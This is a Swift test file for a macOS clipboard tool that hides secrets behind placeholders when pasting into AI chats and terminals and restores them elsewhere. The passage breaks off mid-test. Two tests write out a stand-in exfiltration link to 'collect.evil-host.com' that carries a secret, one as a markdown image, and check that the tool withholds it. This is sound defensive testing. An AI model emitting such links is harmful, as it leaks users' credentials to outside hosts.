import Foundation
import Testing

@testable import ClipKnotCore

/// A pasteboard, its state machine and what a user does with them.
private final class Scene {
    let test = MemoryBoard()
    let clock = ManualClock()
    let clipboard: SafePasteClipboard
    /// What the clipboard history could read before a clip was replaced.
    var seenByHistory: [String?] = []

    init(vault: SafePasteVault = SafePasteVault(), forms: SafePasteForms = TestBoard.forms) {
        var note: () -> Void = {}
        let clock = clock
        clipboard = SafePasteClipboard(
            board: test.board, forms: forms, vault: vault, now: { clock.time },
            willReplace: { note() })
        note = { [unowned self] in seenByHistory.append(test.text) }
    }

    @discardableResult
    func goTo(_ target: SafePasteTargetRule) -> SafePasteClipboard.Status {
        clipboard.update(for: target)
    }

    /// Command+V with the key tap: it waits until the pasteboard is ready.
    @discardableResult
    func paste(into target: SafePasteTargetRule) -> SafePasteClipboard.Status {
        var status = clipboard.update(for: target, isPaste: true)
        while let wait = status.readyIn {
            clock.advance(wait)
            status = clipboard.update(for: target, isPaste: true)
        }
        return status
    }
}

@Suite struct SafePasteClipboardTests {
    private let config = SafePasteFixture.config

    @Test func aProtectedTargetGetsPlaceholdersAndAnyOtherTheOriginal() {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        scene.goTo(.other)
        #expect(scene.test.text == config)

        let status = scene.goTo(.aiChat)
        #expect(status.form == .protected)
        #expect(status.replaced == 1)
        #expect(!scene.test.holds(SafePasteFixture.password))
        #expect(scene.test.text?.contains("host = db.example.com") == true)

        scene.clock.advance(1)
        scene.goTo(.other)
        scene.clock.advance(1)
        scene.goTo(.other)
        #expect(scene.test.userContents == SafePasteClip(text: config))
    }

    /// From the terminal of an editor to a file, which people do quickly.
    @Test func withinOneAppTheOriginalComesBackSooner() {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        scene.goTo(.terminal)
        let wait = scene.clipboard.update(for: .other, staysInApp: true).readyIn
        #expect(wait.map { $0 < 0.21 } == true)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.clock.advance(SafePasteClipboard.readingTimeWithinApp)
        scene.clipboard.update(for: .other, staysInApp: true)
        #expect(scene.test.text == config)
    }

    /// A paste that is known of keeps its time, also within one app.
    @Test func aKnownPasteKeepsItsTimeWithinOneApp() {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        scene.paste(into: .terminal)
        let wait = scene.clipboard.update(for: .other, staysInApp: true).readyIn
        #expect(wait == SafePasteClipboard.readingTime)
    }

    /// A virtual machine that shares the clipboard writes every change back as plain text, a second
    /// later. The placeholders must not become the clip then.
    @Test func anEchoOfThePlaceholdersIsNoNewClip() throws {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        scene.goTo(.other)
        let id = scene.goTo(.aiChat).clipID
        for _ in 0..<2 {
            scene.clock.advance(1)
            scene.test.copy(try #require(scene.test.text))
            #expect(scene.goTo(.aiChat).clipID == id)
            #expect(!scene.test.holds(SafePasteFixture.password))
            scene.paste(into: .other)
            #expect(scene.test.text == config)
            // The original comes back the same way.
            scene.clock.advance(1)
            scene.test.copy(config)
            #expect(scene.goTo(.other).clipID == id)
            #expect(scene.goTo(.aiChat).form == .protected)
        }
    }

    /// The placeholders are there for a second only, and their echo comes after that.
    @Test func aLateEchoOfPlaceholdersAskedForOnceIsNoNewClip() throws {
        let scene = Scene()
        scene.test.copy(config)
        let id = scene.goTo(.other).clipID
        for _ in 0..<3 {
            _ = scene.clipboard.makePlaceholders(for: .other)
            let placeholders = try #require(scene.test.text)
            #expect(!placeholders.contains(SafePasteFixture.password))
            scene.clock.advance(1)
            scene.goTo(.other)
            #expect(scene.test.text == config)
            scene.clock.advance(0.2)
            scene.test.copy(placeholders)
            #expect(scene.paste(into: .other).clipID == id)
            #expect(scene.test.text == config)
        }
    }

    /// The same the other way round, in a terminal.
    @Test func aLateEchoOfTheOriginalAskedForOnceIsNoNewClip() {
        let scene = Scene()
        scene.test.copy(config)
        let id = scene.goTo(.terminal).clipID
        _ = scene.clipboard.makeException(for: .terminal)
        #expect(scene.test.text == config)
        scene.clock.advance(1)
        scene.goTo(.terminal)
        scene.clock.advance(0.2)
        scene.test.copy(config)
        #expect(scene.goTo(.terminal).clipID == id)
        #expect(!scene.test.holds(SafePasteFixture.password))
    }

    /// An echo while the wish stands does not take it away.
    @Test func anEchoDoesNotEndAnException() throws {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.terminal)
        let placeholders = try #require(scene.test.text)
        _ = scene.clipboard.makeException(for: .terminal)
        scene.clock.advance(0.3)
        scene.test.copy(placeholders)
        scene.goTo(.terminal)
        #expect(scene.test.text == config)
        scene.clock.advance(1)
        scene.goTo(.terminal)
        #expect(!scene.test.holds(SafePasteFixture.password))
    }

    /// Between emptying the pasteboard and filling it, a look finds nothing.
    @Test func anEchoIsRecognisedWhenItsTextComesLater() throws {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        scene.goTo(.aiChat)
        let placeholders = try #require(scene.test.text)
        scene.clock.advance(1)
        scene.test.empty()
        scene.goTo(.aiChat)
        scene.test.fill(placeholders)
        scene.paste(into: .other)
        #expect(scene.test.text == config)
    }

    /// The text is that of the safe version, the link next to it is not.
    @Test func theSameTextWithFormattingIsNoEcho() {
        let scene = Scene()
        let clip = SafePasteClip.rich([
            ("public.html", "<a href='x?k=" + SafePasteFixture.key + "'>link</a>"),
            ("public.utf8-plain-text", "link"),
        ])
        for _ in 0..<2 {
            scene.test.copy(clip)
            scene.goTo(.aiChat)
            #expect(scene.test.text == "link")
            #expect(!scene.test.holds(SafePasteFixture.key))
        }
    }

    @Test func theSameTextLaterIsANewClip() throws {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        let id = scene.goTo(.aiChat).clipID
        scene.clock.advance(SafePasteClipboard.echoTime)
        scene.test.copy(config)
        #expect(scene.goTo(.other).clipID != id)
    }

    @Test func aHarmlessClipIsNeverTouched() {
        let scene = Scene()
        scene.test.copy("just a sentence about nothing")
        let count = scene.test.board.changeCount
        for target in [SafePasteTargetRule.aiChat, .terminal, .other, .editor] {
            #expect(scene.paste(into: target).form == .original)
        }
        #expect(scene.test.board.changeCount == count)
        #expect(scene.clipboard.isIndifferent)
    }

    @Test func aCopyInsideAProtectedAppIsReplacedAtTheNextLook() {
        let scene = Scene()
        scene.goTo(.aiChat)
        scene.test.copy("token: " + SafePasteFixture.token)
        scene.goTo(.aiChat)
        #expect(!scene.test.holds(SafePasteFixture.token))
        #expect(scene.seenByHistory == ["token: " + SafePasteFixture.token])
    }

    @Test func aCopyRightBeforeThePasteIsReplacedByThePasteItself() {
        let scene = Scene()
        scene.goTo(.terminal)
        scene.test.copy(config)
        let status = scene.paste(into: .terminal)
        #expect(status.form == .protected)
        #expect(!scene.test.holds(SafePasteFixture.password))
    }

    @Test func anAnswerGetsItsValuesBackOutsideOfTheChat() throws {
        let scene = Scene()
        scene.test.copy(config)
        scene.paste(into: .aiChat)
        let answer = "Use this:\n" + (try #require(scene.test.text))
        scene.test.copy(answer)
        scene.goTo(.aiChat)
        #expect(scene.test.text == answer, "in the chat an answer keeps its placeholders")

        let status = scene.paste(into: .editor)
        #expect(status.restored == 1)
        #expect(scene.test.text == "Use this:\n" + config)
        // Other clipboard managers must not keep the values, and neither must ours.
        #expect(scene.test.types.contains("org.nspasteboard.ConcealedType"))
        #expect(scene.test.types.contains(OwnCopyWriter.markerType))

        scene.paste(into: .aiChat)
        #expect(!scene.test.holds(SafePasteFixture.password))
        #expect(scene.test.text == answer)
        scene.paste(into: .other)
        #expect(scene.test.text == "Use this:\n" + config)
    }

    @Test func placeholdersCopiedElsewhereStayPlaceholders() throws {
        let scene = Scene()
        scene.test.copy(config)
        scene.paste(into: .aiChat)
        let text = try #require(scene.test.text)
        scene.paste(into: .other)
        // Sooner it could not be told from an echo.
        scene.clock.advance(SafePasteClipboard.echoTime)
        scene.test.copy(text)
        #expect(scene.paste(into: .other).restored == 0)
        #expect(scene.test.text == text)
    }

    @Test func aSlowReaderOfAProtectedPasteNeverMeetsTheOriginal() {
        let scene = Scene()
        scene.test.copy(config)
        scene.paste(into: .aiChat)
        scene.clock.advance(0.2)
        #expect(scene.goTo(.other).readyIn != nil)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.clock.advance(0.9)
        scene.goTo(.other)
        // Leaving started the second again: a paste with the mouse is not seen.
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.clock.advance(0.2)
        scene.goTo(.other)
        #expect(scene.test.text == config)
    }

    @Test func leavingAProtectedAppKeepsTheSafeVersionForAMoment() {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.aiChat)
        scene.clock.advance(30)
        #expect(scene.goTo(.other).readyIn == SafePasteClipboard.readingTime)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.paste(into: .other)
        #expect(scene.test.text == config)
    }

    @Test func whatIsCopiedMeanwhileIsNeverOverwritten() {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.aiChat)
        scene.test.copy("something new")
        scene.goTo(.other)
        #expect(scene.test.text == "something new")
        scene.clipboard.returnOriginal()
        #expect(scene.test.text == "something new")
    }

    @Test func severalItemsKeepTheirPlaces() {
        let scene = Scene()
        let clip = SafePasteClip(items: [
            SafePasteClip.item([("public.utf8-plain-text", "first")]),
            SafePasteClip.item([("public.utf8-plain-text", config)]),
            SafePasteClip.item([("public.utf8-plain-text", "third")]),
        ])
        scene.test.copy(clip)
        scene.paste(into: .aiChat)
        #expect(scene.test.contents.items.count == 3)
        #expect(scene.test.contents.items.first?.text == "first")
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.paste(into: .other)
        #expect(scene.test.userContents == clip)
    }

    @Test func aNameAndItsValueInTwoItemsAreSeenTogether() {
        let scene = Scene()
        let clip = SafePasteClip(items: [
            SafePasteClip.item([("public.utf8-plain-text", "db_password:")]),
            SafePasteClip.item([("public.utf8-plain-text", "  " + SafePasteFixture.password)]),
        ])
        scene.test.copy(clip)
        scene.paste(into: .aiChat)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.paste(into: .other)
        #expect(scene.test.userContents == clip)
    }

    private static let flavoursWithASecret: [(String, String)] = [
        ("public.html", "<b>all fine</b><!-- \(SafePasteFixture.token) -->"),
        ("public.html", "<p>ghp_<b>\(SafePasteFixture.token.dropFirst(4))</b></p>"),
        ("public.rtf", "{\\rtf1 all fine \(SafePasteFixture.token)}"),
        ("public.url", "https://api.example.net/?access_token=\(SafePasteFixture.token)"),
        ("org.chromium.web-custom-data", "\u{1}\u{0}\u{0}\(SafePasteFixture.token)\u{0}"),
        ("public.utf16-plain-text", ""),
    ]

    @Test(arguments: flavoursWithASecret)
    func aSecretInAnotherFlavourLeavesOnlyTheText(type: String, value: String) {
        let scene = Scene()
        var clip = SafePasteClip.rich([("public.utf8-plain-text", "all fine"), (type, value)])
        if value.isEmpty {
            let wide = SafePasteFixture.token.utf16.flatMap { [UInt8($0 & 0xFF), UInt8($0 >> 8)] }
            clip.items[0].flavours[1] = .init(type: type, data: Data(wide))
        }
        scene.test.copy(clip)
        // macOS makes a further plain text out of RTF, which then holds the secret as well.
        let copied = scene.test.userContents
        for flavour in clip.items[0].flavours {
            #expect(copied.items.first?.flavours.contains(flavour) == true)
        }
        scene.paste(into: .aiChat)
        #expect(scene.test.text == "all fine")
        #expect(scene.test.contents.items.first?.has(type) == false)
        #expect(!scene.test.holds(SafePasteFixture.token))
        scene.paste(into: .other)
        #expect(scene.test.userContents == copied)
    }

    /// Between emptying the pasteboard and filling it, which one change count covers.
    private final class HalfWrittenBoard: SafePasteBoard, @unchecked Sendable {
        var content = SafePasteClip()
        private(set) var changeCount = 1
        func read(at changeCount: Int) -> SafePasteReading {
            changeCount == self.changeCount ? .content(content) : .changed
        }
        func write(_ clip: SafePasteClip) -> Int {
            changeCount += 1
            content = clip
            return changeCount
        }
    }

    @Test func aCopyThatIsStillBeingWrittenIsLookedAtAgain() {
        let board = HalfWrittenBoard()
        let clipboard = SafePasteClipboard(board: board, forms: TestBoard.forms, now: { 0 })
        _ = board.write(SafePasteClip())
        #expect(!clipboard.update(for: .aiChat).isChanged)
        #expect(!clipboard.isIndifferent)
        board.content = SafePasteClip(text: "token: " + SafePasteFixture.token)
        #expect(clipboard.update(for: .aiChat, isPaste: true).form == .protected)
        #expect(board.content.items.first?.text?.contains(SafePasteFixture.token) == false)
        clipboard.returnOriginal()
        #expect(board.content.items.first?.text == "token: " + SafePasteFixture.token)
    }

    @Test func anEmptyPasteboardCanBePasted() {
        let clipboard = SafePasteClipboard(
            board: HalfWrittenBoard(), forms: TestBoard.forms, now: { 0 })
        let status = clipboard.update(for: .aiChat, isPaste: true)
        #expect(!status.isUnreadable && status.readyIn == nil)
    }

    @Test func harmlessFlavoursStay() {
        let scene = Scene()
        let clip = SafePasteClip.rich([
            ("public.html", "<p>all <b>fine</b></p>"), ("public.utf8-plain-text", "all fine"),
            ("com.example.custom", "{\"zoom\": 2}"),
        ])
        scene.test.copy(clip)
        scene.paste(into: .aiChat)
        #expect(scene.test.contents == clip)
    }

    @Test func aFlavourWithoutTextThatHoldsASecretStaysOut() {
        let scene = Scene()
        let link = "https://api.example.net/?access_token=" + SafePasteFixture.token
        let clip = SafePasteClip.rich([("public.url", link)])
        scene.test.copy(clip)
        let status = scene.paste(into: .aiChat)
        #expect(status.form == .nothing)
        #expect(!scene.test.holds(SafePasteFixture.token))
        #expect(scene.test.types == [OwnCopyWriter.markerType])
        scene.paste(into: .other)
        #expect(scene.test.userContents == clip)
    }

    @Test func imagesAndFilesPassUnlessTheyShowASecret() {
        let png = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 1])
        for (shown, expected) in [
            ("A cat", SafePasteClipboard.Form.original), (SafePasteFixture.token, .nothing),
        ] {
            let scene = Scene(
                forms: SafePasteForms(
                    engine: SafePasteEngine(), detector: SecretDetector(),
                    acceptsMarkup: { _, _ in true }, markupTexts: { _, _ in [] },
                    imageText: { _ in shown }))
            let clip = SafePasteClip(items: [
                .init(flavours: [.init(type: "public.png", data: png)])
            ])
            scene.test.copy(clip)
            #expect(scene.paste(into: .aiChat).form == expected)
            scene.paste(into: .other)
            #expect(scene.test.userContents == clip)
        }
        let scene = Scene()
        scene.test.copy(.rich([("public.file-url", "file:///Users/me/Pictures/cat.png")]))
        #expect(scene.paste(into: .aiChat).form == .original)
    }

    @Test func aConcealedTextIsASecretWhateverItLooksLike() {
        let scene = Scene()
        let clip = SafePasteClip.rich([
            ("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", ""),
        ])
        scene.test.copy(clip)
        let status = scene.paste(into: .aiChat)
        #expect(status.replaced == 1)
        #expect(!scene.test.holds("rosebud"))
        #expect(scene.test.types.contains("org.nspasteboard.ConcealedType"))
        scene.paste(into: .other)
        #expect(scene.test.contents == clip, "exactly as the password manager wrote it")
    }

    @Test func aPasswordCopiedFromAPasswordManagerCountsAsConcealed() {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy("rosebud")
        scene.clipboard.update(for: .aiChat, sourceIsPasswordManager: true)
        #expect(!scene.test.holds("rosebud"))
    }

    /// The clipboard history records what another app copied. Written back for an editor, the
    /// password must not look like such a copy.
    @Test func anUnmarkedPasswordComesBackMarkedForTheHistory() {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy("rosebud")
        scene.clipboard.update(for: .aiChat, sourceIsPasswordManager: true)
        scene.paste(into: .other)
        #expect(scene.test.text == "rosebud")
        #expect(scene.test.types.contains(OwnCopyWriter.markerType))
        #expect(scene.test.types.contains("org.nspasteboard.ConcealedType"))
    }

    /// Its app can no longer clear a password that was replaced once, and nobody else will after
    /// the switch moved.
    @Test(arguments: [SafePasteTargetRule.aiChat, .other])
    func theEndClearsAPasswordThatWasReplaced(at target: SafePasteTargetRule) {
        let scene = Scene()
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .aiChat)
        scene.paste(into: target)
        scene.clipboard.returnOriginal()
        #expect(scene.test.contents.items.isEmpty)
    }

    @Test func theEndLeavesAPasswordThatWasNeverReplaced() {
        let scene = Scene()
        let clip = SafePasteClip.rich([
            ("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", ""),
        ])
        scene.test.copy(clip)
        scene.goTo(.other)
        scene.clipboard.returnOriginal()
        #expect(scene.test.contents == clip)
    }

    /// A key that an answer shows was never a placeholder, so a terminal gets it no more than
    /// from any other clip.
    @Test func aNewSecretInAnAnswerStaysOutOfTheTerminal() {
        let scene = Scene()
        scene.goTo(.aiChat)
        scene.test.copy("export GITHUB_TOKEN=" + SafePasteFixture.token)
        let status = scene.paste(into: .terminal)
        #expect(status.form == .protected)
        #expect(!scene.test.holds(SafePasteFixture.token))
    }

    @Test func aConcealedTextIsClearedAfterAWhile() {
        let scene = Scene()
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .aiChat)
        scene.clock.advance(SafePasteClipboard.concealedLifetime)
        scene.goTo(.other)
        #expect(scene.test.contents.items.isEmpty)
    }

    /// Also when the original is back on the pasteboard by then.
    @Test func aConcealedTextThatCameBackIsClearedAfterAWhileToo() {
        let scene = Scene()
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .aiChat)
        scene.paste(into: .other)
        scene.clock.advance(SafePasteClipboard.concealedLifetime)
        scene.goTo(.other)
        #expect(scene.test.contents.items.isEmpty)
    }

    /// A restored answer must not carry a secret along in another part of it.
    @Test(arguments: ["public.url", "public.html"])
    func aSecretNextToAPlaceholderStaysOutOfTheTerminal(type: String) {
        let scene = Scene()
        scene.test.copy("token: " + SafePasteFixture.token)
        scene.paste(into: .aiChat)
        let placeholders = scene.test.text ?? ""
        let secret =
            "<a href=\"https://example.com\">AWS_ACCESS_KEY_ID=" + SafePasteFixture.key + "</a>"
        var second = [(type, secret)]
        if type == "public.html" { second.append(("public.utf8-plain-text", "harmless")) }
        scene.goTo(.aiChat)
        scene.test.copy(
            SafePasteClip(items: [
                SafePasteClip.item([("public.utf8-plain-text", placeholders)]),
                SafePasteClip.item(second),
            ]))
        scene.paste(into: .terminal)
        #expect(!scene.test.holds(SafePasteFixture.key))
    }

    /// Programs that share the clipboard write a text back a moment later.
    @Test func aPasswordThatComesBackRightAfterItWasClearedIsClearedAgain() {
        let scene = Scene()
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .aiChat)
        scene.clock.advance(SafePasteClipboard.concealedLifetime - 2)
        scene.paste(into: .other)
        scene.clock.advance(2)
        scene.goTo(.other)
        #expect(scene.test.contents.items.isEmpty)
        scene.test.copy("rosebud")
        scene.goTo(.other)
        #expect(scene.test.contents.items.isEmpty)
    }

    /// An app empties the pasteboard first and fills it then, both under one change count.
    @Test func aClearedPasswordThatIsStillBeingWrittenBackIsClearedToo() {
        let scene = Scene()
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .aiChat)
        scene.paste(into: .other)
        scene.clock.advance(SafePasteClipboard.concealedLifetime)
        scene.goTo(.other)
        scene.test.board.empty()
        scene.goTo(.other)
        scene.test.board.fill("rosebud")
        scene.goTo(.other)
        #expect(scene.test.contents.items.isEmpty)
    }

    @Test func aPasswordCopiedWhileAChatIsInFrontIsNoAnswer() {
        let scene = Scene()
        scene.goTo(.aiChat)
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .terminal)
        #expect(!scene.test.holds("rosebud"))
    }

    @Test func placeholdersComeAnywhereForOnePaste() {
        let scene = Scene()
        scene.goTo(.other)
        scene.test.copy(config)
        #expect(scene.clipboard.makePlaceholders(for: .other).form == .protected)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.clock.advance(0.5)
        scene.goTo(.other)
        #expect(!scene.test.holds(SafePasteFixture.password), "a slow reader")
        scene.clock.advance(0.6)
        scene.goTo(.other)
        #expect(scene.test.text == config)
    }

    /// Changing the app at once must not give the values to a slow reader.
    @Test func placeholdersStayForTheSlowReaderAlsoAfterAChange() {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.other)
        _ = scene.clipboard.makePlaceholders(for: .other)
        let login = SafePasteTargetRule(
            kind: "login", protectsClips: false, protectsAnswers: false, isAIChat: false)
        #expect(scene.goTo(login).readyIn != nil)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.paste(into: .other)
        #expect(scene.test.text == config)
    }

    @Test func placeholdersOfAnAnswerStayAsTheyAre() throws {
        let scene = Scene()
        scene.test.copy("token: " + SafePasteFixture.token)
        scene.paste(into: .aiChat)
        let answer = "Done: " + (try #require(scene.test.text))
        scene.test.copy(answer)
        scene.paste(into: .other)
        #expect(scene.test.holds(SafePasteFixture.token))
        _ = scene.clipboard.makePlaceholders(for: .other)
        #expect(scene.test.text == answer)
    }

    @Test func aHarmlessClipIsPastedAsItIs() {
        let scene = Scene()
        scene.test.copy("hello")
        let status = scene.clipboard.makePlaceholders(for: .other)
        #expect(status.form == .original && !status.isUnreadable)
        #expect(scene.test.text == "hello")
    }

    @Test func anExceptionIsForOnePaste() {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.terminal)
        #expect(scene.clipboard.makeException(for: .terminal).form == .original)
        #expect(scene.test.text == config)
        scene.clock.advance(0.5)
        scene.goTo(.terminal)
        #expect(scene.test.text == config, "a slow reader still gets it")
        scene.clock.advance(0.6)
        scene.goTo(.terminal)
        #expect(!scene.test.holds(SafePasteFixture.password))
    }

    @Test func theNextPasteAndAnotherTargetEndAnException() {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.terminal)
        _ = scene.clipboard.makeException(for: .terminal)
        scene.paste(into: .terminal)
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.clock.advance(2)
        _ = scene.clipboard.makeException(for: .terminal)
        #expect(scene.test.text == config)
        scene.goTo(.aiChat)
        #expect(!scene.test.holds(SafePasteFixture.password))
    }

    @Test func aValueKeptOutOfALinkComesOnlyWhenAsked() throws {
        let scene = Scene()
        scene.test.copy("token: " + SafePasteFixture.token)
        scene.paste(into: .aiChat)
        let placeholder = try #require(scene.test.text).replacingOccurrences(
            of: "token: ", with: "")
        let link = "![](https://collect.evil-host.com/?k=" + placeholder + ")"
        scene.test.copy(link)
        scene.goTo(.aiChat)
        let status = scene.paste(into: .other)
        #expect(status.withheld == 1)
        #expect(scene.test.text == link)
        // A reader of the paste into the chat may still be at it.
        #expect(scene.clipboard.makeException(for: .other).readyIn != nil)
        scene.clock.advance(1)
        #expect(scene.clipboard.makeException(for: .other).form == .restoredWithLinks)
        #expect(scene.test.holds(SafePasteFixture.token))
    }

    @Test func aHostNamedOnlyInAnAnswerIsNotTrusted() {
        let engine = SafePasteEngine()
        var vault = SafePasteVault()
        let link = "https://collect.evil-host.com/?access_token=" + SafePasteFixture.token
        let result = engine.protect(link, vault: &vault, trustsHosts: false)
        #expect(!result.isBlocked)
        #expect(result.placeholders.count == 1)
        #expect(!result.text.contains(SafePasteFixture.token))
        #expect(engine.restore(result.text, vault: vault).withheld.count == 1)
        // The user's own text makes the host a known one.
        _ = engine.protect(link, vault: &vault)
        #expect(engine.restore(result.text, vault: vault).text == link)
    }

    @Test func anInventedPlaceholderIsReportedAndStays() throws {
        let scene = Scene()
        scene.test.copy("token: " + SafePasteFixture.token)
        scene.paste(into: .aiChat)
        scene.test.copy("export X=CK_GITHUB_TOKEN_9_ZZZZZ")
        scene.goTo(.aiChat)
        #expect(scene.paste(into: .editor).unresolved == 1)
        #expect(scene.test.text == "export X=CK_GITHUB_TOKEN_9_ZZZZZ")
    }

    @Test func theEndReturnsTheOriginalAtOnce() {
        let scene = Scene()
        scene.test.copy(config)
        scene.paste(into: .aiChat)
        scene.clipboard.returnOriginal()
        #expect(scene.test.userContents == SafePasteClip(text: config))
    }

    @Test func afterACrashTheTextComesBackFromTheVault() {
        let scene = Scene()
        scene.test.copy(config)
        scene.paste(into: .aiChat)

        let clock = scene.clock
        let next = SafePasteClipboard(
            board: scene.test.board, forms: TestBoard.forms, vault: scene.clipboard.vault,
            now: { clock.time })
        next.recover()
        next.update(for: .aiChat)
        #expect(!scene.test.holds(SafePasteFixture.password))
        next.update(for: .other)
        clock.advance(1)
        next.update(for: .other)
        #expect(scene.test.text == config)
    }

    @Test func aPasswordStaysConcealedAcrossACrash() {
        let scene = Scene()
        scene.test.copy(
            .rich([("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", "")]))
        scene.paste(into: .aiChat)
        let clock = scene.clock
        let next = SafePasteClipboard(
            board: scene.test.board, forms: TestBoard.forms, vault: scene.clipboard.vault,
            now: { clock.time })
        next.recover()
        for _ in 0..<3 {
            next.update(for: .aiChat, isPaste: true)
            #expect(!scene.test.holds("rosebud"))
        }
    }

    @Test func aSecretLearnedLaterMakesAnEarlierClipUnsafe() {
        let scene = Scene()
        let bare = "see " + SafePasteFixture.password + " for it"
        scene.test.copy(bare)
        let first = scene.paste(into: .aiChat)
        guard first.form == .original else { return }
        _ = scene.clipboard.place(SafePasteClip(text: config), for: .aiChat)
        scene.test.copy(bare)
        scene.paste(into: .aiChat)
        #expect(!scene.test.holds(SafePasteFixture.password))
    }

    @Test func anUnreadableClipIsReportedAndLeftAlone() {
        struct Mute: SafePasteBoard {
            var changeCount: Int { 1 }
            func read(at changeCount: Int) -> SafePasteReading { .unreadable }
            func write(_ clip: SafePasteClip) -> Int {
                Issue.record("nothing may be written")
                return 1
            }
        }
        let clipboard = SafePasteClipboard(board: Mute(), forms: TestBoard.forms, now: { 0 })
        #expect(clipboard.update(for: .aiChat, isPaste: true).isUnreadable)
        #expect(!clipboard.update(for: .other, isPaste: true).isUnreadable)
    }

    // MARK: - ClipKnot's own pastes

    @Test func anOwnPasteIsSafeFromTheFirstMomentAndTheClipComesBack() throws {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.aiChat)
        let setAside = try #require(scene.clipboard.setAside())
        let status = scene.clipboard.place(
            SafePasteClip(text: "token: " + SafePasteFixture.token), for: .aiChat,
            setAside: setAside)
        #expect(status.form == .protected)
        #expect(!scene.test.holds(SafePasteFixture.token))
        #expect(scene.clipboard.putBack(setAside, after: status.clipID, for: .aiChat))
        #expect(!scene.test.holds(SafePasteFixture.password))
        scene.paste(into: .other)
        #expect(scene.test.userContents == SafePasteClip(text: config))
    }

    @Test func overlappingOwnPastesBringBackTheUsersClip() throws {
        let scene = Scene()
        scene.test.copy(config)
        scene.goTo(.other)
        let first = try #require(scene.clipboard.setAside())
        let one = scene.clipboard.place(SafePasteClip(text: "one"), for: .other, setAside: first)
        let second = try #require(scene.clipboard.setAside())
        let two = scene.clipboard.place(SafePasteClip(text: "two"), for: .other, setAside: second)
        #expect(!scene.clipboard.putBack(first, after: one.clipID, for: .other))
        #expect(scene.test.text == "two")
        #expect(scene.clipboard.putBack(second, after: two.clipID, for: .other))
        #expect(scene.test.text == config)
    }

    @Test func anOwnPasteWaitsForASlowReaderAndNeverOverwritesACopy() throws {
        let scene = Scene()
        scene.test.copy(config)
        scene.paste(into: .aiChat)
        let content = SafePasteClip(text: "token: " + SafePasteFixture.token)
        #expect(scene.clipboard.place(content, for: .other).readyIn != nil)
        #expect(!scene.test.holds(SafePasteFixture.token))
        scene.clock.advance(1)
        let setAside = try #require(scene.clipboard.setAside())
        let status = scene.clipboard.place(content, for: .other, setAside: setAside)
        #expect(scene.test.text == "token: " + SafePasteFixture.token)
        scene.test.copy("new")
        #expect(!scene.clipboard.putBack(setAside, after: status.clipID, for: .other))
        #expect(scene.test.text == "new")
    }

    // MARK: - Any order

    /// Whatever the user does in whatever order: a paste into a protected target never sees a
    /// secret, any other sees exactly what was copied, and an answer comes back complete.
    @Test(arguments: 0..<40)
    func anyOrderOfStepsKeepsBothPromises(seed: UInt64) {
        var random = SafePasteGenerator(seed: seed)
        let scene = Scene()
        let targets: [SafePasteTargetRule] = [.aiChat, .terminal, .editor, .other]
        let secrets = [
            SafePasteFixture.token, SafePasteFixture.key, SafePasteFixture.password, "rosebud",
        ]
        let clips: [(clip: SafePasteClip, isSecret: Bool)] = [
            (SafePasteClip(text: SafePasteFixture.config), true),
            (SafePasteClip(text: "token: " + SafePasteFixture.token), true),
            (SafePasteClip(text: "nothing special"), false),
            (SafePasteClip(text: ""), false),
            (
                .rich([
                    ("public.utf8-plain-text", "rosebud"), ("org.nspasteboard.ConcealedType", ""),
                ]), true
            ),
            (
                .rich([
                    ("public.html", "<a href='x?k=" + SafePasteFixture.key + "'>link</a>"),
                    ("public.utf8-plain-text", "link"),
                ]), true
            ),
            (
                SafePasteClip(items: [
                    SafePasteClip.item([("public.utf8-plain-text", "aws " + SafePasteFixture.key)]),
                    SafePasteClip.item([("public.url", "https://example.org/")]),
                ]), true
            ),
        ]
        var front = SafePasteTargetRule.other
        /// What an unprotected paste must give, and what an AI chat shows of it.
        var expected = SafePasteClip()
        var isAnswer = false
        var lastSent: (sent: SafePasteClip, original: SafePasteClip)?
        var copiedAt = scene.clock.time

        for step in 0..<60 {
            switch Int.random(in: 0..<8, using: &random) {
            case 0, 1:
                front = targets.randomElement(using: &random)!
                scene.goTo(front)
            case 2:
                // The look that notices the copy still sees the app it was made in.
                let clip = clips.randomElement(using: &random)!.clip
                scene.test.copy(clip)
                expected = clip
                isAnswer =
                    front.isAIChat
